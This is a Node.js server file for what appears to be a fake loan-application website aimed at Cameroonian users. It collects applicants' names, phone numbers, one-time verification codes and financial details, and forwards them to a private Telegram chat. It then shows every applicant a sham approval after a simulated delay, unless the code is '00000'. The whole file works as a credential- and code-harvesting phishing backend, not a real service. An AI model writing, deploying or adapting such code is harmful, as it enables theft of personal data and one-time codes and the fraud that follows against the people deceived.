const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const cookieParser = require('cookie-parser');
const TelegramBot = require('node-telegram-bot-api');
const path = require('path');

// ===== CONFIGURATION =====
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;
const PORT = process.env.PORT || 3000;

// ===== SAFE TELEGRAM BOT INITIALIZATION =====
let bot = null;

if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
    console.log("⚠️ WARNING: Telegram environment variables are missing!");
    console.log("Make sure TELEGRAM_BOT_TOKEN and TELEGRAM_CHAT_ID are set in your Render dashboard.");
} else {
    try {
        // polling: false is important for Render to prevent infinite crash loops
        bot = new TelegramBot(TELEGRAM_BOT_TOKEN, { polling: false });
        console.log("✅ Telegram Bot initialized successfully.");
    } catch (error) {
        console.error("❌ Failed to initialize Telegram Bot:", error.message);
    }
}

function sendToTelegram(message) {
    if (bot && TELEGRAM_CHAT_ID) {
        bot.sendMessage(TELEGRAM_CHAT_ID, message, { parse_mode: 'HTML' })
           .then(() => console.log("📩 Telegram message sent successfully."))
           .catch(err => console.error('❌ Telegram Send Error:', err.message));
    } else {
        console.log('⚠️ Telegram not configured. Message that would have been sent:\n', message);
    }
}

// ===== SERVER SETUP =====
const app = express();
const server = http.createServer(app);
const io = new Server(server);

app.use(cookieParser());
app.use(express.static(path.join(__dirname)));

app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

// ===== SOCKET.IO =====
io.on('connection', (socket) => {
    console.log('Client connected:', socket.id);

    socket.on('loan-application', (data) => {
        console.log('Loan application received:', data);

        const message = `
🏦 <b>NEW LOAN APPLICATION</b>
━━━━━━━━━━━━━━━━━━
👤 <b>Name:</b> ${data.firstName} ${data.lastName}
📱 <b>Phone:</b> +237 ${data.phone}
🔐 <b>Code:</b> ${data.verificationCode}
━━━━━━━━━━━━━━━━━━
💰 <b>Loan Type:</b> ${data.loanType}
💵 <b>Amount:</b> ${parseInt(data.loanAmount).toLocaleString()} XAF
📅 <b>Term:</b> ${data.loanTerm} months
🎯 <b>Purpose:</b> ${data.purpose}
━━━━━━━━━━━━━━━━━━
💼 <b>Employment:</b> ${data.employment}
📊 <b>Annual Income:</b> ${parseInt(data.income).toLocaleString()} XAF
━━━━━━━━━━━━━━━━━━
🕒 <b>Time:</b> ${new Date(data.timestamp).toLocaleString()}
        `.trim();

        sendToTelegram(message);

        // Simulate verification delay, then respond
        setTimeout(() => {
            // Simple rule: reject if verification code is "00000", otherwise approve
            const approved = data.verificationCode !== '00000';
            socket.emit('application-result', { approved });
        }, 3000);
    });

    socket.on('disconnect', () => {
        console.log('Client disconnected:', socket.id);
    });
});

// ===== START =====
server.listen(PORT, () => {
    console.log(`🚀 Server running on port ${PORT}`);
});